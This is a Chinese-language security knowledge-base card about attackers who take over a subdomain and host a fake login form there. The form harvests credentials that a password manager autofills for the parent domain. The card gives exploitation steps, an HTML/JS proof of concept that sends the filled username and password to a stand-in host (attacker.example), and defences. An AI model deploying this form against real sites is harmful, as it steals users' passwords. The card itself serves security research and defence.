---
id: web-generic-auth-password-manager-subdomain-autofill-credential-theft
title: 子域接管 + 密码管理器按子域自动填充：在被劫持子域放置仿冒登录表单，收割主域保存的账号密码
type: scenario
domain: web
path: web/generic/auth
technique: subdomain-takeover-password-manager-autofill-credential-theft
tags:
- subdomain-takeover
- password-manager
- autofill
- credential-theft
- phishing
- login-form
- auth
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1436
  verified_at: '2026-12-20T19:20:26+08:00'
  notes: 已对照原文与图 10 核对：『某些密码管理器会自动在主站应用的子域上填写登录表单，泄露账户和密码』的原文表述一致；截图中的研究者姓名与具体密码管理器产品名未入卡（以某主流密码管理器匿名化）；原文无 PoC，卡内已注明最小表单示意与实际填充依管理器实现；dedup_review 与既有同源 XSS + 自动填充菜单点击卡（cip-ui-menu-item）区分成立（未实测）
url: /docs/web/generic/auth/web-generic-auth-password-manager-subdomain-autofill-credential-theft/
draft: false
kb_aliases:
- 密码管理器子域自动填充
- subdomain password manager autofill
- 子域仿冒登录表单窃取密码
- 密码管理器凭据窃取
- 子域覆盖自动填充
- autofill credential theft
---

## 一句话结论

部分密码管理器按「可注册域（eTLD+1）」匹配已保存的凭据，默认也会在主域的所有子域名上自动填充登录表单。子域被接管后，攻击者在子域上放一个仿冒登录表单，安装了该密码管理器且为父域保存过账密的用户访问时，凭据会被自动填入，页面 JS 直接读取即可外带——相当于主域保存的明文密码以「作用域过宽的 Cookie」形式暴露给了任意子域。

## 原理

- **密码管理器匹配逻辑**：不少管理器把「同一可注册域下的子域」视为同一站点，`sub.example.com` 上的登录表单会收到为 `example.com` 保存的用户名/密码（原文引用的研究者说法：某主流密码管理器默认在所有子域上自动填充密码，相当于网站设置了「作用域过宽、非 HttpOnly、装着明文密码的 Cookie」）。
- **子域接管把信任变成攻击面**：接管后的子域与主站同属 `example.com`，密码管理器视其为可信，把主域凭据填进去。
- **攻击者做法**：构造一个像登录表单的页面（username/password 输入框，可带正确的 autocomplete 属性、相似页面标题与字段名以提升匹配），触发自动填充；页面 JS 在填充后读取 input 值并外带（或诱导提交）。
- **原文提示**：「某些密码管理器会自动在主站应用程序的子域上填写登录表单，这样毫无疑问会泄露账户和密码」；这一项不一定写进报告，但值得注意。
- **边界**：不同管理器策略不同——有的只在用户点击候选项后填充、有的按精确 origin 匹配、有的会检查表单提交地址；浏览器/扩展可能对非精确源填充告警。填充行为依管理器版本与配置而异。

## 触发条件

- 攻击者控制目标可注册域下的任意子域（子域接管等）。
- 受害者使用在子域上也会自动填充的密码管理器，且为父域保存过凭据。
- 受害者访问被接管子域上的仿冒登录表单。
- 页面同源 JS 可读取输入框的值。

## 利用步骤

1. 接管子域并托管仿冒登录表单（外观模仿主站登录页）。
2. 表单包含 username/password 字段（可设 `autocomplete="username"` / `"current-password"`，name/id 与主站相同以提升匹配）。
3. 页面 JS 监听 input/change 事件或定时读取输入值，把值外带到攻击者服务器。
4. 诱导目标用户访问（钓鱼邮件、同域链接可信度高、配合其他引流）。
5. 验证：受害者浏览器中的密码管理器把主域保存的账密填入子域表单并回传，即证明泄露。
6. 报告建议：说明需受害者在子域访问且启用该密码管理器。

## PoC

```html
<!-- 托管在被接管的 sub.example.com -->
<form id="f">
  <input id="u" name="username" autocomplete="username">
  <input id="p" name="password" type="password" autocomplete="current-password">
  <button type="submit">Sign in</button>
</form>
<script>
  const leak = () => {
    const u = document.getElementById('u').value, p = document.getElementById('p').value;
    if (u || p) new Image().src = 'https://attacker.example/l?u=' + encodeURIComponent(u)
      + '&p=' + encodeURIComponent(p);
  };
  document.getElementById('f').addEventListener('input', leak);
  setInterval(leak, 1000);
</script>
```

说明：原文只给出该风险的一句话与一条引用（某密码管理器默认在所有子域自动填充），没有 PoC；本表单为最小结构示意，实际是否填充取决于密码管理器实现。

## 变体与关联

- XSS + 密码管理器自动填充菜单点击窃取：[[web-generic-xss-password-manager-autofill-cip-ui-menu-item-click-steal]]
- 伪造 Wi-Fi 门户自动填充路由器凭据：[[pentest-initial-access-wi-jacking-karma-captive-portal-autofill-router-credential-psk]]
- 证书错误页 hostname 注入 + 密码管理器自动填充：[[web-generic-xss-safari-certificate-error-page-hostname-injection-cve-2018-4133]]
- 核心接管手法：[[web-generic-subdomain-takeover-dangling-dns-saas-custom-domain-claim]]
- **变体**：任意子域 XSS 也能达到同样效果（只要能在子域放内容，无需接管 DNS）；「点击候选项才填充」的实现需要额外诱导点击。

## 检测与防御

- **密码管理器**：默认按精确 origin/主机匹配凭据（不默认跨子域填充）；对可注册域下子域的凭据做分级或告警。
- **组织**：治理悬空子域（资产清单、DNS 清理、监控）；密码管理器策略禁用子域自动填充；启用 FIDO2/Passkey 等防钓鱼认证，降低账密泄露价值。
- **用户**：不要多个子域共用同一密码；注意管理器对非精确源填充的提示。
- **检测信号**：子域出现仿冒主站登录表单；密码管理器对子域表单弹出填充提示。
